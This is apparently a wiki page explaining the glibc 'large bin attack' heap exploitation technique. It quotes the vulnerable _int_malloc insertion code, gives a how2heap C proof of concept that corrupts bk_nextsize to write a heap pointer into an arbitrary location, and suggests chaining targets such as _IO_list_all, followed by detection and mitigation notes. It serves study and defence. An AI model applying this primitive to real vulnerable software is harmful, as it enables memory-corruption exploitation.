# large bin attack

> Corrupt a large bin chunk's `bk_nextsize` pointer so that glibc's `_int_malloc` large-bin insertion path writes a controlled chunk address into an attacker-chosen location, yielding a single arbitrary write.

## Mechanism

!!! note "Invariant abused"
    When `_int_malloc` inserts a chunk into a large bin, chunks are kept on a size-ordered `fd_nextsize`/`bk_nextsize` skip-list. If the freshly sorted `victim` is **smaller** than the current smallest chunk in the bin, glibc takes the branch that links it at the tail. The smallest-chunk branch performs two unguarded pointer writes:

    ```c
    /* from _int_malloc, large bin insertion, glibc 2.35 */
    if ((unsigned long) (size) < (unsigned long) chunksize_nomask (bck->bk)) {
        fwd = bck;
        bck = bck->bk;
        victim->fd_nextsize = fwd->fd;
        victim->bk_nextsize = fwd->fd->bk_nextsize;
        fwd->fd->bk_nextsize = victim->bk_nextsize->fd_nextsize = victim;
    }
    ```

    The expression `victim->bk_nextsize->fd_nextsize = victim` dereferences `bk_nextsize`, which was copied from an already-binned chunk. If the attacker controls that already-binned chunk's `bk_nextsize`, then `X->fd_nextsize = victim` writes `victim`'s address to `X + offsetof(malloc_chunk, fd_nextsize)`. On 64-bit, `fd_nextsize` sits at offset `0x20` in the chunk, so the target pointer is placed as `&target - 0x20` (i.e. `target` minus 4 words). The two integrity checks added in glibc 2.30 (`if (fwd->bk_nextsize->fd_nextsize != fwd)` and `if (bck->fd != fwd)`) live on the *insert-in-the-middle* path and do **not** guard this smallest-chunk branch — that is why the technique survives modern glibc.

## Walkthrough

The how2heap PoC (`glibc_2.35/large_bin_attack.c`) overwrites a global `target` with the address of a chunk:

```c
size_t target = 0;
size_t *p1 = malloc(0x428);   // large chunk
malloc(0x18);                  // guard, blocks top consolidation
size_t *p2 = malloc(0x418);   // smaller chunk, same large bin
malloc(0x18);                  // guard

free(p1);
malloc(0x438);                 // sort p1 into the large bin

free(p2);                      // p2 now sits in the unsorted bin

// corrupt the already-binned chunk's bk_nextsize:
p1[3] = (size_t)(&target - 4); // p1[3] == p1->bk_nextsize

malloc(0x438);                 // sorts p2; smaller-than-p1 branch fires
// -> target == (size_t)p2
```

??? example "Expected output"
    ```
    The target value is 0
    Now p2 is a chunk in unsortedbin, and p1 is a chunk in largebin.
    We overwrite the largebin chunk p1's bk_nextsize with &target-4 ...
    The target value is now 0x... (== address of p2)
    ```

!!! warning "Footguns"
    - The two chunks must land in the **same** large bin and `p2 < p1`; if `p2 > p1` the allocator takes the middle-insert branch instead, which *is* checked.
    - Guard allocations between large chunks are mandatory: without them adjacent frees consolidate and the layout collapses.
    - The write deposits a **heap pointer** (`victim`), not an arbitrary value. To pivot to a fully controlled write, aim `target` at another corruptible structure (e.g. `_IO_list_all`, a `tcache`/`fastbin` head, or a `__free_hook`-adjacent qword) so that planting a heap pointer there bootstraps a stronger primitive (House of Storm chains this with an unsorted-bin attack).

## Detection

Heap consistency assertions (`MALLOC_CHECK_`, `glibc malloc` hardened builds) and allocator instrumentation that validates `fd_nextsize`/`bk_nextsize` reciprocity on every insertion will trip when the skip-list invariant is violated. AddressSanitizer / a guard-page allocator detects the underlying out-of-bounds write that corrupts `bk_nextsize` in the first place.

## Mitigation

glibc 2.30 added the two reciprocity checks above, which kill the *middle-insert* variant but not the smallest-chunk branch. Hardened allocators that XOR-encode or fully revalidate the nextsize links, or that randomize bin layout, raise the bar. The root cause is always a separate write primitive (overflow / UAF) corrupting an in-bin chunk; eliminating that removes the attack.

## References

- [shellphish/how2heap — glibc_2.35/large_bin_attack.c](https://github.com/shellphish/how2heap/blob/master/glibc_2.35/large_bin_attack.c)
- [glibc malloc.c — _int_malloc large bin insertion (raw PoC quote)](https://raw.githubusercontent.com/shellphish/how2heap/master/glibc_2.35/large_bin_attack.c)
